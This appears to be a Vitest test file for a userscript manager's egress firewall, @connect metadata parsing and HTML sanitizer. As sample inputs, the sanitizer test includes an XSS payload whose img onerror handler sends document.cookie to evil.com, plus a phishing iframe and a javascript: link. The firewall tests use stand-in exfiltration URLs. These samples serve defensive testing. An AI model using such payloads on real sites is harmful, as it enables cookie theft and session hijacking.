import { describe, it, expect } from 'vitest';
import { validateScriptConnect, sanitizeHtml } from '../src/utils/security';
import { parseUserScript, generateMetadataHeader } from '../src/utils/parser';

describe('Outbound Egress Firewall & @connect Directives', () => {
  it('permits any host when wildcard "*" is declared in @connect', () => {
    const res = validateScriptConnect('https://api.unknown-server.com/v1/data', ['*']);
    expect(res.permitted).toBe(true);
  });

  it('permits matching domain and subdomains', () => {
    const connects = ['github.com', 'api.twitter.com'];

    // Direct match
    expect(validateScriptConnect('https://github.com/user/repo', connects).permitted).toBe(true);
    // Subdomain match
    expect(validateScriptConnect('https://api.github.com/graphql', connects).permitted).toBe(true);
    expect(validateScriptConnect('https://raw.github.com/file', connects).permitted).toBe(true);

    // Explicit subdomain
    expect(validateScriptConnect('https://api.twitter.com/tweets', connects).permitted).toBe(true);
  });

  it('blocks undeclared external hosts', () => {
    const connects = ['api.github.com', 'localhost'];
    const res = validateScriptConnect('https://malicious-exfiltration-server.org/steal', connects);

    expect(res.permitted).toBe(false);
    expect(res.reason).toContain('Autobrow Egress Firewall');
    expect(res.reason).toContain('malicious-exfiltration-server.org');
  });

  it('supports "self" directive for current page origin', () => {
    const connects = ['self'];
    const currentOrigin = 'https://dashboard.stripe.com/payments';

    const sameOriginRes = validateScriptConnect('https://dashboard.stripe.com/api/balance', connects, currentOrigin);
    expect(sameOriginRes.permitted).toBe(true);

    const crossOriginRes = validateScriptConnect('https://evil.com/leak', connects, currentOrigin);
    expect(crossOriginRes.permitted).toBe(false);
  });

  it('parses and serializes @connect directives in userscripts correctly', () => {
    const code = `// ==UserScript==
// @name         Egress Test Script
// @version      1.0.0
// @match        https://example.com/*
// @connect      api.github.com
// @connect      raw.githubusercontent.com
// ==/UserScript==
console.log("running");`;

    const { metadata } = parseUserScript(code);
    expect(metadata.connects).toEqual(['api.github.com', 'raw.githubusercontent.com']);

    const serialized = generateMetadataHeader(metadata);
    expect(serialized).toContain('// @connect      api.github.com');
    expect(serialized).toContain('// @connect      raw.githubusercontent.com');
  });

  it('sanitizes dangerous HTML tags and inline event handlers', () => {
    const maliciousHtml = `
      <div class="user-card">
        <h3>User Profile</h3>
        <script>alert("XSS")</script>
        <img src="avatar.jpg" onerror="fetch('https://evil.com/cookie?c='+document.cookie)" />
        <iframe src="https://evil.com/phish"></iframe>
        <a href="javascript:steal()">Click me</a>
      </div>
    `;

    const safeHtml = sanitizeHtml(maliciousHtml);
    expect(safeHtml).not.toContain('<script');
    expect(safeHtml).not.toContain('<iframe');
    expect(safeHtml).not.toContain('onerror=');
    expect(safeHtml).not.toContain('javascript:');
    expect(safeHtml).toContain('User Profile');
  });
});
